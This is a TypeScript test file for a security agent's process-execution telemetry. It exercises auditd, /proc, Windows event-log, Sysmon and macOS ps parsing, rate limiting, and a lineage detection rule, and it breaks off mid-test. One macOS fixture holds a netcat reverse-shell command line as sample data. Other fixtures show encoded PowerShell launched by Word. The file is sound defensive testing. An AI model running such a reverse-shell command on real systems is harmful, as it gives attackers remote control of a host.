/**
 * Agent Process-Exec Telemetry + Process-Tree Lineage Tests
 *
 * Exercises agent/exsiem-proctree.js with fully injected exec/fs//proc/clock
 * collaborators — no live auditd, /proc, Windows or ps needed:
 *  - auditd execve parse: SYSCALL+EXECVE+CWD+PATH record-group correlation by
 *    event id, argv → cmdline reconstruction (incl. hex-encoded args), uid/auid
 *    → username via /etc/passwd, parent resolution via /proc/<ppid>
 *  - /proc-poll fallback: a new pid is detected between ticks with ppid/comm/
 *    cmdline/user; an exited parent is handled (parentName null); baseline seed
 *    is silent
 *  - Windows Security 4688 (parent from Creator Process, cmdline when present)
 *    and Sysmon EventID 1 (richer: cmdline, ParentImage, user) parsing
 *  - macOS ps-diff fallback (new pid with ppid lineage)
 *  - rate limiting: emits over the per-second cap are dropped with a periodic
 *    drop-count summary event
 *  - exec → pre-detection: a lineage rule fires on the richer exec stream
 *  - audit rule add/remove bookkeeping: only OUR execve rule (key exsiem_exec)
 *    is added/removed, the ruleset is never flushed (-D), coexists with
 *    whodata's exsiem_fim
 *  - collectors that throw or return garbage never propagate
 *
 * Same standalone style as tests/agent-whodata.test.ts.
 */

import { readFileSync } from "fs";
import { createRequire } from "module";

const requireCjs = createRequire(import.meta.url);
const {
  createProcTree,
  AUDIT_KEY,
  DEFAULT_MAX_EVENTS_PER_SEC,
  DEFAULT_BURST_SECONDS,
  reconstructCmdline,
  parseProcStat,
  parseProcStatusUid,
  decodeProcCmdline,
  parseWindows4688,
  parseSysmon1,
  parsePsOutput,
} = requireCjs("../agent/exsiem-proctree.js");
const { createPreDetect } = requireCjs("../agent/exsiem-predetect.js");

// ── Test framework ────────────────────────────────────────────────────────────
let passed = 0;
let failed = 0;
const failures: string[] = [];

function assert(cond: boolean, name: string) {
  if (cond) { passed++; process.stdout.write(`  ✅ ${name}\n`); }
  else { failed++; failures.push(name); process.stdout.write(`  ❌ ${name}\n`); }
}
function assertEq(a: any, e: any, name: string) {
  const ok = JSON.stringify(a) === JSON.stringify(e);
  if (!ok) process.stdout.write(`     got: ${JSON.stringify(a)}  expected: ${JSON.stringify(e)}\n`);
  assert(ok, name);
}
function section(n: string) { console.log(`\n── ${n} ──`); }

const PASSWD = "root:x:0:0:root:/root:/bin/bash\nalice:x:1000:1000:Alice:/home/alice:/bin/bash\nbob:x:1001:1001::/home/bob:/bin/sh\n";
const AUID_UNSET = 4294967295;

// ── Harness ───────────────────────────────────────────────────────────────────
interface Harness {
  events: any[];
  execCalls: string[];
  logs: string[];
  clock: { t: number };
  pt: any;
}

function makeProcTree(opts: {
  platform?: string;
  auditctlAvailable?: boolean;
  sysmonPresent?: boolean;
  files?: Record<string, string>;      // path -> text (readFile)
  bufs?: Record<string, Buffer>;       // path -> buffer (readFileBuf)
  links?: Record<string, string>;      // path -> readlink target
  dirs?: string[][];                   // readdir("/proc") result per call
  psOutputs?: string[];                // exec("ps ...") result per call
  execThrows?: Record<string, string>; // cmd prefix -> error
  evalProcess?: (rec: any) => any[];
  maxEventsPerSec?: number;
  maxBurst?: number;
  selfPid?: number;
  startAt?: number;
} = {}): Harness {
  const events: any[] = [];
  const execCalls: string[] = [];
  const logs: string[] = [];
  const clock = { t: opts.startAt ?? 1_800_000_000_000 };
  let dirCall = 0;
  let psCall = 0;

  const pt = createProcTree({
    platform: opts.platform || "linux",
    now: () => clock.t,
    maxEventsPerSec: opts.maxEventsPerSec,
    maxBurst: opts.maxBurst,
    selfPid: opts.selfPid,
    log: (m: string) => logs.push(m),
    emit: (ev: any) => events.push(ev),
    evalProcess: opts.evalProcess || (() => []),
    exec: (cmd: string) => {
      execCalls.push(cmd);
      for (const pref of Object.keys(opts.execThrows || {})) {
        if (cmd.startsWith(pref)) throw new Error((opts.execThrows as any)[pref]);
      }
      if (cmd.startsWith("auditctl -s")) {
        if (opts.auditctlAvailable) return "enabled 1\npid 999\n";
        throw new Error("auditctl: command not found");
      }
      if (cmd.startsWith("auditctl")) return ""; // -a / -d succeed
      if (cmd.includes("gli") && cmd.includes("Sysmon")) {
        if (opts.sysmonPresent) return "creationTime: ...\n";
        throw new Error("channel not found");
      }
      if (cmd.startsWith("ps ")) {
        const out = (opts.psOutputs || [])[psCall] ?? "";
        psCall++;
        return out;
      }
      return "";
    },
    readFile: (p: string) => {
      if (p === "/etc/passwd") return opts.files?.["/etc/passwd"] ?? PASSWD;
      if (opts.files && p in opts.files) return opts.files[p];
      throw new Error("ENOENT " + p);
    },
    readFileBuf: (p: string) => {
      if (opts.bufs && p in opts.bufs) return opts.bufs[p];
      throw new Error("ENOENT " + p);
    },
    readlink: (p: string) => {
      if (opts.links && p in opts.links) return opts.links[p];
      throw new Error("EINVAL " + p);
    },
    readdir: (_p: string) => {
      const res = (opts.dirs || [])[dirCall] ?? (opts.dirs || [])[(opts.dirs || []).length - 1] ?? [];
      dirCall++;
      return res;
    },
    statSync: (_p: string) => ({ ino: 1, size: 0 }),
    openSync: () => 3,
    readSync: () => 0,
    closeSync: () => {},
  });

  return { events, execCalls, logs, clock, pt };
}

const execEvents = (h: Harness) => h.events.filter((e) => e.source === "process-exec" && e.level === "info");
const dropSummaries = (h: Harness) => h.events.filter((e) => e.source === "process-exec" && e.level === "warn" && e.metadata && e.metadata.droppedCount != null);
const detections = (h: Harness) => h.events.filter((e) => e.source === "pre-detection");

// ── Pure helpers ──────────────────────────────────────────────────────────────
section("Pure helpers");
{
  assertEq(reconstructCmdline({ argc: "3", a0: '"/bin/sh"', a1: '"-c"', a2: '"ls -la"' }), "/bin/sh -c ls -la", "reconstructCmdline: quoted argv");
  // a2 hex-encodes "ls -la" (6C 73 20 2D 6C 61) — decodeAuditField decodes it.
  assertEq(reconstructCmdline({ argc: "3", a0: '"/bin/sh"', a1: '"-c"', a2: "6C73202D6C61" }), "/bin/sh -c ls -la", "reconstructCmdline: hex-encoded arg decoded");
  assertEq(reconstructCmdline({ a0: '"only"' }), "only", "reconstructCmdline: no argc counts a<N> fields");
  assertEq(reconstructCmdline({}), null, "reconstructCmdline: empty -> null");

  assertEq(parseProcStat("2000 (python3) S 1000 2000 0"), { comm: "python3", ppid: 1000 }, "parseProcStat basic");
  assertEq(parseProcStat("2000 (weird )( name) S 1000 2000"), { comm: "weird )( name", ppid: 1000 }, "parseProcStat: comm with spaces/parens (split on last ')')");
  assertEq(parseProcStat("garbage"), null, "parseProcStat: garbage -> null");

  assertEq(parseProcStatusUid("Name:\tsh\nUid:\t1001\t1001\t1001\t1001\n"), 1001, "parseProcStatusUid");
  assertEq(parseProcStatusUid("no uid here"), null, "parseProcStatusUid: absent -> null");

  assertEq(decodeProcCmdline(Buffer.from("node\0-e\0console.log(1)\0")), "node -e console.log(1)", "decodeProcCmdline: NUL-joined");
  assertEq(decodeProcCmdline(Buffer.from("")), null, "decodeProcCmdline: empty -> null");

  assertEq(parsePsOutput("100 1 root /sbin/init /sbin/init\n200 100 alice bash /bin/bash -i"),
    [{ pid: 100, ppid: 1, user: "root", comm: "init", cmdline: "/sbin/init" },
     { pid: 200, ppid: 100, user: "alice", comm: "bash", cmdline: "/bin/bash -i" }],
    "parsePsOutput: two rows with comm basename");
}

// ── auditd execve parse ───────────────────────────────────────────────────────
section("auditd execve parse + correlation");
{
  const h = makeProcTree({
    platform: "linux",
    auditctlAvailable: true,
    files: { "/proc/1000/comm": "bash\n" },
    bufs: { "/proc/1000/cmdline": Buffer.from("bash\0-i\0") },
  });
  const id = "456";
  // auid=1000 (alice) but uid=0 — the login uid wins for attribution.
  h.pt.ingestLine(`type=SYSCALL msg=audit(1712345678.123:${id}): arch=c000003e syscall=59 success=yes exit=0 ppid=1000 pid=2000 auid=1000 uid=0 gid=0 comm="sh" exe="/usr/bin/dash" key="exsiem_exec"`);
  h.pt.ingestLine(`type=EXECVE msg=audit(1712345678.123:${id}): argc=3 a0="/bin/sh" a1="-c" a2=6C73202D6C61`);
  h.pt.ingestLine(`type=CWD msg=audit(1712345678.123:${id}): cwd="/home/alice"`);
  h.pt.ingestLine(`type=PATH msg=audit(1712345678.123:${id}): item=0 name="/bin/sh" nametype=NORMAL`);
  h.pt.ingestLine(`type=EOE msg=audit(1712345678.123:${id}):`);

  const evs = execEvents(h);
  assert(evs.length === 1, "auditd: one exec event after EOE");
  const m = evs[0].metadata;
  assertEq(m.pid, 2000, "auditd: pid");
  assertEq(m.ppid, 1000, "auditd: ppid");
  assertEq(m.uid, 0, "auditd: uid");
  assertEq(m.user, "alice", "auditd: auid 1000 -> alice (login uid wins over uid 0)");
  assertEq(m.exe, "/usr/bin/dash", "auditd: exe from SYSCALL");
  assertEq(m.comm, "sh", "auditd: comm");
  assertEq(m.cmdline, "/bin/sh -c ls -la", "auditd: cmdline reconstructed (incl hex arg)");
  assertEq(m.cwd, "/home/alice", "auditd: cwd");
  assertEq(m.parentName, "bash", "auditd: parent resolved via /proc/<ppid>/comm");
  assertEq(m.parentCmd, "bash -i", "auditd: parentCmd via /proc/<ppid>/cmdline");
  assertEq(m.execSource, "auditd", "auditd: execSource tag");
}
{
  // auid unset (daemon) -> fall back to uid for the username.
  const h = makeProcTree({ platform: "linux", auditctlAvailable: true });
  const id = "77";
  h.pt.ingestLine(`type=SYSCALL msg=audit(1712345678.500:${id}): syscall=59 ppid=1 pid=3000 auid=${AUID_UNSET} uid=0 comm="cron" exe="/usr/sbin/cron" key="exsiem_exec"`);
  h.pt.ingestLine(`type=EXECVE msg=audit(1712345678.500:${id}): argc=1 a0="/usr/sbin/cron"`);
  h.pt.ingestLine(`type=EOE msg=audit(1712345678.500:${id}):`);
  const evs = execEvents(h);
  assert(evs.length === 1, "auditd: daemon exec emitted");
  assertEq(evs[0].metadata.user, "root", "auditd: unset auid falls back to uid 0 -> root");
  assertEq(evs[0].metadata.parentName, null, "auditd: parent unresolvable -> null (best-effort)");
}
{
  // A record group for a DIFFERENT key (whodata's exsiem_fim) must be ignored —
  // proves the two audit consumers coexist without cross-talk.
  const h = makeProcTree({ platform: "linux", auditctlAvailable: true });
  const id = "88";
  h.pt.ingestLine(`type=SYSCALL msg=audit(1712345678.600:${id}): syscall=257 ppid=1 pid=4000 auid=1000 uid=1000 comm="vi" exe="/usr/bin/vi" key="exsiem_fim"`);
  h.pt.ingestLine(`type=PATH msg=audit(1712345678.600:${id}): item=0 name="/etc/passwd" nametype=NORMAL`);
  h.pt.ingestLine(`type=EOE msg=audit(1712345678.600:${id}):`);
  assert(execEvents(h).length === 0, "auditd: another key's group (exsiem_fim) is ignored");
}

// ── /proc-poll fallback ───────────────────────────────────────────────────────
section("/proc-poll fallback");
{
  const h = makeProcTree({
    platform: "linux",
    auditctlAvailable: false, // forces proc-poll
    dirs: [["1", "1000"], ["1", "1000", "2000"]], // seed, then new pid 2000
    files: {
      "/proc/2000/stat": "2000 (python3) S 1000 2000 0 0 -1",
      "/proc/2000/comm": "python3\n",
      "/proc/2000/status": "Name:\tpython3\nUid:\t1001\t1001\t1001\t1001\n",
      "/proc/2000/loginuid": "1001",
      "/proc/1000/comm": "bash\n",
    },
    bufs: {
      "/proc/2000/cmdline": Buffer.from("python3\0-c\0print(1)\0"),
      "/proc/1000/cmdline": Buffer.from("bash\0"),
    },
    links: { "/proc/2000/exe": "/usr/bin/python3.11" },
  });
  const src = h.pt.start();
  assertEq(src, "proc-poll", "proc-poll: source selected when auditd absent");
  assert(h.pt.isPollDriven() === true, "proc-poll: is poll-driven (agent drives poll)");

  h.pt.poll(); // seeds baseline silently
  assert(execEvents(h).length === 0, "proc-poll: baseline seed emits nothing");

  h.pt.poll(); // pid 2000 is new
  const evs = execEvents(h);
  assert(evs.length === 1, "proc-poll: exactly one new-pid exec event");
  const m = evs[0].metadata;
  assertEq(m.pid, 2000, "proc-poll: new pid");
  assertEq(m.ppid, 1000, "proc-poll: ppid from /proc/<pid>/stat");
  assertEq(m.comm, "python3", "proc-poll: comm");
  assertEq(m.cmdline, "python3 -c print(1)", "proc-poll: cmdline from /proc/<pid>/cmdline");
  assertEq(m.uid, 1001, "proc-poll: uid from status");
  assertEq(m.user, "bob", "proc-poll: loginuid 1001 -> bob");
  assertEq(m.exe, "/usr/bin/python3.11", "proc-poll: exe from readlink");
  assertEq(m.parentName, "bash", "proc-poll: parent resolved");
  assertEq(m.execSource, "proc-poll", "proc-poll: execSource tag");
}
{
  // Exited parent: the new pid's ppid points at a gone process -> parent null.
  const h = makeProcTree({
    platform: "linux",
    auditctlAvailable: false,
    dirs: [["1"], ["1", "5000"]],
    files: {
      "/proc/5000/stat": "5000 (orphan) S 4999 5000 0",
      "/proc/5000/comm": "orphan\n",
      "/proc/5000/status": "Uid:\t0\t0\t0\t0\n",
      "/proc/5000/loginuid": "0",
      // NOTE: /proc/4999/* intentionally absent -> parent read throws
    },
    bufs: { "/proc/5000/cmdline": Buffer.from("orphan\0") },
  });
  h.pt.start();
  h.pt.poll(); // seed
  h.pt.poll(); // pid 5000 new, parent 4999 gone
  const evs = execEvents(h);
  assert(evs.length === 1, "proc-poll: orphan exec emitted");
  assertEq(evs[0].metadata.parentName, null, "proc-poll: exited parent -> parentName null (honest)");
  assertEq(evs[0].metadata.ppid, 4999, "proc-poll: ppid still recorded even when parent gone");
}

// ── Windows 4688 / Sysmon 1 ───────────────────────────────────────────────────
section("Windows 4688 + Sysmon 1");
{
  const rec4688 = parseWindows4688([
    "Event[0]:",
    "  Event ID: 4688",
    "  New Process Name: C:\\Windows\\System32\\cmd.exe",
    "  New Process ID: 0x1a4",
    "  Creator Process Name: C:\\Windows\\explorer.exe",
    "  Creator Process ID: 0x64",
    "  Process Command Line: cmd.exe /c whoami",
    "  Account Name: ALICE",
  ].join("\n"));
  assertEq(rec4688.pid, 0x1a4, "4688: New Process ID hex -> int");
  assertEq(rec4688.ppid, 0x64, "4688: Creator Process ID -> ppid");
  assertEq(rec4688.comm, "cmd.exe", "4688: New Process basename -> comm");
  assertEq(rec4688.parentName, "explorer.exe", "4688: Creator Process -> parentName");
  assertEq(rec4688.cmdline, "cmd.exe /c whoami", "4688: command line when policy enabled");
  assertEq(rec4688.user, "ALICE", "4688: Account Name -> user");
  assertEq(rec4688.source, "eventlog", "4688: source tag");

  // Without the cmdline policy, cmdline falls back to the image path.
  const noCmd = parseWindows4688("Event ID: 4688\n  New Process Name: C:\\a\\b.exe\n  New Process ID: 0x10\n  Creator Process Name: C:\\x\\p.exe\n  Creator Process ID: 0x4");
  assertEq(noCmd.cmdline, "C:\\a\\b.exe", "4688: no cmdline policy -> falls back to image path");

  assertEq(parseWindows4688("Event ID: 4624\nAccount Name: x"), null, "4688: non-4688 event -> null");

  const sys = parseSysmon1([
    "Event[1]:",
    "  Provider Name: Microsoft-Windows-Sysmon",
    "  Event ID: 1",
    "  Image: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    "  ProcessId: 4321",
    "  CommandLine: powershell.exe -enc AAAA",
    "  CurrentDirectory: C:\\Users\\alice\\",
    "  User: CORP\\alice",
    "  ParentImage: C:\\Program Files\\Microsoft Office\\winword.exe",
    "  ParentProcessId: 100",
    "  ParentCommandLine: winword.exe /n doc.docx",
    "  Hashes: SHA256=ABC123",
  ].join("\n"));
  assertEq(sys.pid, 4321, "sysmon1: ProcessId");
  assertEq(sys.ppid, 100, "sysmon1: ParentProcessId");
  assertEq(sys.comm, "powershell.exe", "sysmon1: Image basename");
  assertEq(sys.cmdline, "powershell.exe -enc AAAA", "sysmon1: CommandLine");
  assertEq(sys.user, "CORP\\alice", "sysmon1: User");
  assertEq(sys.parentName, "winword.exe", "sysmon1: ParentImage -> parentName");
  assertEq(sys.parentCmd, "winword.exe /n doc.docx", "sysmon1: ParentCommandLine");
  assertEq(sys.cwd, "C:\\Users\\alice\\", "sysmon1: CurrentDirectory -> cwd");
  assertEq(sys.hashes, "SHA256=ABC123", "sysmon1: Hashes");
  assertEq(sys.source, "sysmon", "sysmon1: source tag");

  // handleWindowsEvent prefers the richer Sysmon parse, else 4688.
  const h = makeProcTree({ platform: "win32" });
  h.pt.handleWindowsEvent("Event ID: 4688\n  New Process Name: C:\\a.exe\n  New Process ID: 0x1\n  Creator Process Name: C:\\p.exe\n  Creator Process ID: 0x2\n  Account Name: bob");
  assert(execEvents(h).length === 1, "handleWindowsEvent: 4688 emits an exec event");
  assertEq(execEvents(h)[0].metadata.execSource, "eventlog", "handleWindowsEvent: execSource eventlog");
}

// ── macOS ps-diff ─────────────────────────────────────────────────────────────
section("macOS ps-diff fallback");
{
  const h = makeProcTree({
    platform: "darwin",
    psOutputs: [
      "1 0 root launchd /sbin/launchd\n50 1 alice bash /bin/bash",           // seed
      "1 0 root launchd /sbin/launchd\n50 1 alice bash /bin/bash\n77 50 alice nc /usr/bin/nc -e /bin/sh 10.0.0.1 4444", // new pid 77
    ],
  });
  const src = h.pt.start();
  assertEq(src, "ps", "ps: source on darwin");
  h.pt.poll(); // seed
  assert(execEvents(h).length === 0, "ps: baseline seed silent");
  h.pt.poll(); // pid 77 new
  const evs = execEvents(h);
  assert(evs.length === 1, "ps: one new-pid exec");
  const m = evs[0].metadata;
  assertEq(m.pid, 77, "ps: new pid");
  assertEq(m.ppid, 50, "ps: ppid");
  assertEq(m.comm, "nc", "ps: comm");
  assertEq(m.parentName, "bash", "ps: parent lineage from same ps snapshot");
  assertEq(m.cmdline, "/usr/bin/nc -e /bin/sh 10.0.0.1 4444", "ps: cmdline");
}

// ── Rate limiting / drop-count ────────────────────────────────────────────────
section("Rate limiting");
{
  const h = makeProcTree({ platform: "win32", maxEventsPerSec: 2, maxBurst: 2 });
  const block = (pid: number) => `Event ID: 4688\n  New Process Name: C:\\p${pid}.exe\n  New Process ID: 0x${pid.toString(16)}\n  Creator Process Name: C:\\x.exe\n  Creator Process ID: 0x1\n  Account Name: a`;
  // Five execs in the same clock second, with no burst allowance: only 2 pass.
  for (let i = 1; i <= 5; i++) h.pt.handleWindowsEvent(block(i));
  assert(execEvents(h).length === 2, "rate: cap of 2/s enforced (2 exec events)");
  const sums = dropSummaries(h);
  assert(sums.length >= 1, "rate: a drop-count summary event is emitted");
  const totalDropped = sums.reduce((n, s) => n + s.metadata.droppedCount, 0);
  assert(totalDropped >= 1, "rate: drop summary carries droppedCount >= 1");
  assert(sums[0].level === "warn", "rate: drop summary is a warn");
  // Next second: the window resets and events flow again.
  h.clock.t += 1000;
  h.pt.handleWindowsEvent(block(6));
  assert(execEvents(h).length === 3, "rate: window resets next second");
}
{
  assert(DEFAULT_MAX_EVENTS_PER_SEC === 50 && DEFAULT_BURST_SECONDS === 20, "rate: sane default cap (50/s, bursts of 20 s of it)");
}

// ── A busy Windows host: its backlog drains, and only a real burst is capped ──
// The Windows runner of the windows-agent-e2e lane starts more processes than one
// 200-event read per 30 s could carry, and the 50/s cap was counted against the
// poll's own clock, so a poll's batch all fell in one second. A process started
// there was never reported. Here: 10 execs a second for 45 s (450), polled the
// way the agent polls, against a stand-in wevtutil that honours the cursor and
// the /c cap — every one must arrive, in two polls, with nothing dropped.
section("Windows: a busy host is not left behind");
{
  const t0 = Date.parse("2026-12-28T10:00:00.000Z");
  const all = Array.from({ length: 450 }, (_, i) => ({ at: t0 + 100 * (i + 1), pid: 1000 + i }));
  const xml = (e: { at: number; pid: number }) =>
    `<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><EventID>4688</EventID>` +
    `<TimeCreated SystemTime='${new Date(e.at).toISOString()}'/></System><EventData>` +
    `<Data Name='SubjectUserName'>runner</Data><Data Name='NewProcessId'>0x${e.pid.toString(16)}</Data>` +
    `<Data Name='NewProcessName'>C:\\w\\p${e.pid}.exe</Data><Data Name='ProcessId'>0x4</Data>` +
    `<Data Name='ParentProcessName'>C:\\Windows\\explorer.exe</Data><Data Name='CommandLine'>p${e.pid}.exe --go</Data></EventData></Event>`;
  const clock = { t: t0 };
  const events: any[] = [];
  let reads = 0;
  const pt = createProcTree({
    platform: "win32", now: () => clock.t, emit: (ev: any) => events.push(ev), log: () => {}, evalProcess: () => [],
    exec: (cmd: string) => {
      if (cmd.includes(" gli ")) throw new Error("no sysmon");
      if (!cmd.startsWith("wevtutil qe Security")) return "";
      reads++;
      const cur = /@SystemTime > '([^']+)'/.exec(cmd);
      const after = cur ? Date.parse(cur[1]) : 0;
      const cap = Number(/\/c:(\d+)/.exec(cmd)![1]);
      return all.filter((e) => e.at > after && e.at <= clock.t).slice(0, cap).map(xml).join("");
    },
    readFile: () => { throw new Error("ENOENT"); }, readFileBuf: () => { throw new Error("ENOENT"); },
    readlink: () => { throw new Error("EINVAL"); }, readdir: () => [],
  });
  pt.start();
  pt.stop();                      // the internal timer is not under test; drive the polls by hand
  const poll = () => (pt as any).pollWindows();
  poll();                         // seeds the cursor at t0, emits nothing
  clock.t = t0 + 30_000; poll();  // 300 execs are waiting
  clock.t = t0 + 45_000; poll();  // 150 more
  const execs = events.filter((e) => e.source === "process-exec" && e.message.startsWith("exec:"));
  const drops = events.filter((e) => /rate limit exceeded/.test(e.message || ""));
  assertEq(execs.length, 450, "win busy: all 450 execs of 45 s at 10/s are reported");
  assert(drops.length === 0, `win busy: nothing is dropped for being polled in one go (${drops.map((d) => d.message).join("; ")})`);
  assert(execs.some((e) => e.metadata.comm === "p1449.exe"), "win busy: the newest exec is reported on the poll it happened before");
  assert(reads >= 3, `win busy: a full batch is followed by another read in the same poll (${reads} reads)`);

  // A short burst — 600 execs inside one second (patching, a logon storm; run
  // 52705537678 dropped 627 of them, the lane's own process among them) — is
  // shipped whole.
  const burst = Array.from({ length: 600 }, (_, i) => ({ at: t0 + 60_000 + i, pid: 5000 + i }));
  all.push(...burst);
  for (let t = 46_000; t <= 75_000; t += 15_000) { clock.t = t0 + t; poll(); }
  const burstSeen = events.filter((e) => e.source === "process-exec" && /^p5\d{3}\.exe$/.test(e.metadata?.comm || "")).length;
  assertEq(burstSeen, 600, "win burst: a 600-in-one-second burst is shipped whole");
  assert(!events.some((e) => /rate limit exceeded/.test(e.message || "")), "win burst: …with nothing dropped");
}
// A flood that LASTS is still held to the rate: 300 execs a second for 20 s
// (6,000) ships the burst allowance plus the rate, and says how many it held back.
{
  const h = makeProcTree({ platform: "win32" });
  let detected = 0;
  const h2 = makeProcTree({ platform: "win32", evalProcess: () => { detected++; return []; } });
  for (const hh of [h, h2]) {
    for (let i = 0; i < 6000; i++) {
      const pid = 20000 + i;
      hh.pt.handleWindowsEvent(`Event ID: 4688\n  New Process Name: C:\\f${pid}.exe\n  New Process ID: 0x${pid.toString(16)}\n  Creator Process Name: C:\\x.exe\n  Creator Process ID: 0x1\n  Account Name: a`, hh.clock.t + Math.floor(i / 300) * 1000);
    }
  }
  const shipped = execEvents(h).length;
  const expected = DEFAULT_MAX_EVENTS_PER_SEC * DEFAULT_BURST_SECONDS + DEFAULT_MAX_EVENTS_PER_SEC * 19;
  assert(Math.abs(shipped - expected) <= DEFAULT_MAX_EVENTS_PER_SEC, `flood: 6,000 over 20 s ships the burst plus the rate (${shipped}, about ${expected})`);
  const held = (h.pt as any).stats().dropped + dropSummaries(h).reduce((n, s) => n + s.metadata.droppedCount, 0);
  assertEq(held, 6000 - shipped, "flood: every exec held back is counted");
  assert(dropSummaries(h).length >= 1 && /still checked by on-host detection/.test(dropSummaries(h)[0].message), "flood: the drop summary says the held-back execs were still checked");
  assertEq(detected, 6000, "flood: on-host detection saw all 6,000, including every one the cap held back");
}
{
  const doc = readFileSync(new URL("../agent/README.md", import.meta.url), "utf8").replace(/\s+/g, " ");
  assert(/burst allowance of 20 seconds/.test(doc) && /still checked by on-host detection/.test(doc), "docs: agent/README.md states the burst allowance and that held-back execs are still detected");
}
// The agent's own helpers are its own work: detected, never shipped or counted.
{
  const detected: string[] = [];
  const h = makeProcTree({ platform: "win32", selfPid: 0x1092, maxEventsPerSec: 2, maxBurst: 2, evalProcess: (r: any) => { detected.push(r.cmd); return []; } });
  const ev = (pid: number, parent: number, name: string) => `Event ID: 4688\n  New Process Name: C:\\Windows\\${name}\n  New Process ID: 0x${pid.toString(16)}\n  Creator Process Name: C:\\Program Files\\ExSIEM\\ExSIEMAgent.exe\n  Creator Process ID: 0x${parent.toString(16)}\n  Account Name: SYSTEM`;
  for (let i = 0; i < 10; i++) h.pt.handleWindowsEvent(ev(300 + i, 0x1092, "System32\\WindowsPowerShell\\v1.0\\powershell.exe"));
  h.pt.handleWindowsEvent(ev(400, 0x1, "evil.exe"));
  h.pt.handleWindowsEvent(ev(401, 0x1, "evil2.exe"));
  const shipped = execEvents(h).map((e: any) => e.metadata.comm);
  assertEq(shipped.join(","), "evil.exe,evil2.exe", "self: the agent's own 10 PowerShell runs are not shipped, and do not use up the cap");
  assertEq((h.pt as any).stats().selfSkipped, 10, "self: they are counted");
  assertEq(detected.length, 12, "self: on-host detection still checks the agent's own children");
}

// Where Sysmon is not installed, a poll never asks its channel: each such read
// was a wevtutil that could only fail, run synchronously on the agent's loop.
{
  const h = makeProcTree({ platform: "win32", sysmonPresent: false });
  h.pt.start(); h.pt.stop();
  for (let i = 0; i < 3; i++) { h.clock.t += 30_000; (h.pt as any).pollWindows(); }
  assert(!h.execCalls.some((c) => c.startsWith("wevtutil qe Microsoft-Windows-Sysmon")), `win no sysmon: the Sysmon channel is never queried (${h.execCalls.filter((c) => /qe Microsoft-Windows-Sysmon/.test(c)).length} reads)`);
  assert(h.execCalls.some((c) => c.startsWith("wevtutil qe Security")), "win no sysmon: Security 4688 is still read");
  const hs = makeProcTree({ platform: "win32", sysmonPresent: true });
  hs.pt.start(); hs.pt.stop();
  for (let i = 0; i < 2; i++) { hs.clock.t += 30_000; (hs.pt as any).pollWindows(); }
  assert(hs.execCalls.some((c) => c.startsWith("wevtutil qe Microsoft-Windows-Sysmon")), "win sysmon: with Sysmon installed its channel is read");
}

// ── Exec -> pre-detection (lineage rule fires) ────────────────────────────────
section("Exec -> pre-detection");
{
  const eng = createPreDetect({});
  eng.load({ includeDefaults: false, rules: [
    { id: "office-ps", name: "Office spawns PowerShell", severity: "critical", target: "process",
      match: { all: [
        { field: "parentName", equals: "winword.exe", nocase: true },
        { field: "cmd", contains: "powershell", nocase: true },
      ] } },
  ] });
  const h = makeProcTree({ platform: "win32", evalProcess: (rec) => eng.evalProcess(rec) });
  // A Sysmon 1 whose parent is winword and cmd is powershell -> lineage match.
  h.pt.handleWindowsEvent([
    "Event ID: 1",
    "  Image: C:\\Windows\\System32\\powershell.exe",
    "  ProcessId: 900",
    "  CommandLine: powershell.exe -enc AAA",
    "  ParentImage: C:\\Office\\winword.exe",
    "  ParentProcessId: 12",
  ].join("\n"));
  assert(execEvents(h).length === 1, "predetect: the exec event still ships");
  const dets = detections(h);
  assert(dets.length === 1, "predetect: lineage rule fired on the exec stream");
  assertEq(dets[0].metadata.ruleId, "office-ps", "predetect: correct rule id");
  assertEq(dets[0].metadata.parentName, "winword.exe", "predetect: detection carries parentName lineage");

  // A benign exec (parent not winword) yields no detection but still an event.
  h.pt.handleWindowsEvent("Event ID: 1\n  Image: C:\\x\\ls.exe\n  ProcessId: 901\n  ParentImage: C:\\bash.exe\n  ParentProcessId: 13");
  assert(detections(h).length === 1, "predetect: benign exec produces no new detection");
  assert(execEvents(h).length === 2, "predetect: benign exec still emits its event");
}

// ── Audit rule bookkeeping (coexists with whodata) ────────────────────────────
section("Audit rule bookkeeping");
{
  const h = makeProcTree({ platform: "linux", auditctlAvailable: true });
  const src = h.pt.start();
  assertEq(src, "auditd", "bookkeeping: auditd source when available");
  assert(h.pt.ruleInstalled() === true, "bookkeeping: our execve rule installed");
  const addCalls = h.execCalls.filter((c) => c.startsWith("auditctl -a"));
  assert(addCalls.length === 2, "bookkeeping: b64 + b32 execve rules added");
  assert(addCalls.every((c) => c.includes(`key=${AUDIT_KEY}`)), "bookkeeping: rules tagged with our key exsiem_exec");
  assert(addCalls.some((c) => c.includes("arch=b64")) && addCalls.some((c) => c.includes("arch=b32")), "bookkeeping: both arches");
  assert(addCalls.every((c) => c.includes("-S execve")), "bookkeeping: rules are for execve");
  // Must never touch whodata's key.
  assert(!h.execCalls.some((c) => c.includes("exsiem_fim")), "bookkeeping: never touches whodata's exsiem_fim");

  h.pt.stop();
  const delCalls = h.execCalls.filter((c) => c.startsWith("auditctl -d"));
  assert(delCalls.length === 2, "bookkeeping: stop() removes our two rules");
  assert(delCalls.every((c) => c.includes(`key=${AUDIT_KEY}`)), "bookkeeping: removal targets only our key");
  assert(!h.execCalls.some((c) => /auditctl\s+-D/.test(c)), "bookkeeping: ruleset is NEVER flushed (-D)");
  assert(h.pt.ruleInstalled() === false, "bookkeeping: rule flag cleared after stop");
}

// ── Source selection per platform ─────────────────────────────────────────────
section("Source selection");
{
  assertEq(makeProcTree({ platform: "linux", auditctlAvailable: true }).pt.start(), "auditd", "source: linux+auditd -> auditd");
  assertEq(makeProcTree({ platform: "linux", auditctlAvailable: false }).pt.start(), "proc-poll", "source: linux no auditd -> proc-poll");
  assertEq(makeProcTree({ platform: "darwin" }).pt.start(), "ps", "source: darwin -> ps");
  assertEq(makeProcTree({ platform: "win32", sysmonPresent: false }).pt.start(), "eventlog", "source: win32 no sysmon -> eventlog");
  assertEq(makeProcTree({ platform: "win32", sysmonPresent: true }).pt.start(), "eventlog+sysmon", "source: win32 + sysmon channel -> eventlog+sysmon");
  assertEq(makeProcTree({ platform: "sunos" }).pt.start(), "none", "source: unknown platform -> none");
}

// ── Resilience: throwing / garbage collectors never propagate ─────────────────
section("Resilience");
{
  const h = makeProcTree({ platform: "linux", auditctlAvailable: false, dirs: [[]] });
  // Garbage audit lines / EOE for unknown group / empty — none throw.
  h.pt.ingestLine("this is not an audit line");
  h.pt.ingestLine("");
  h.pt.ingestLine("type=EOE msg=audit(1.1:999):");
  h.pt.flush();
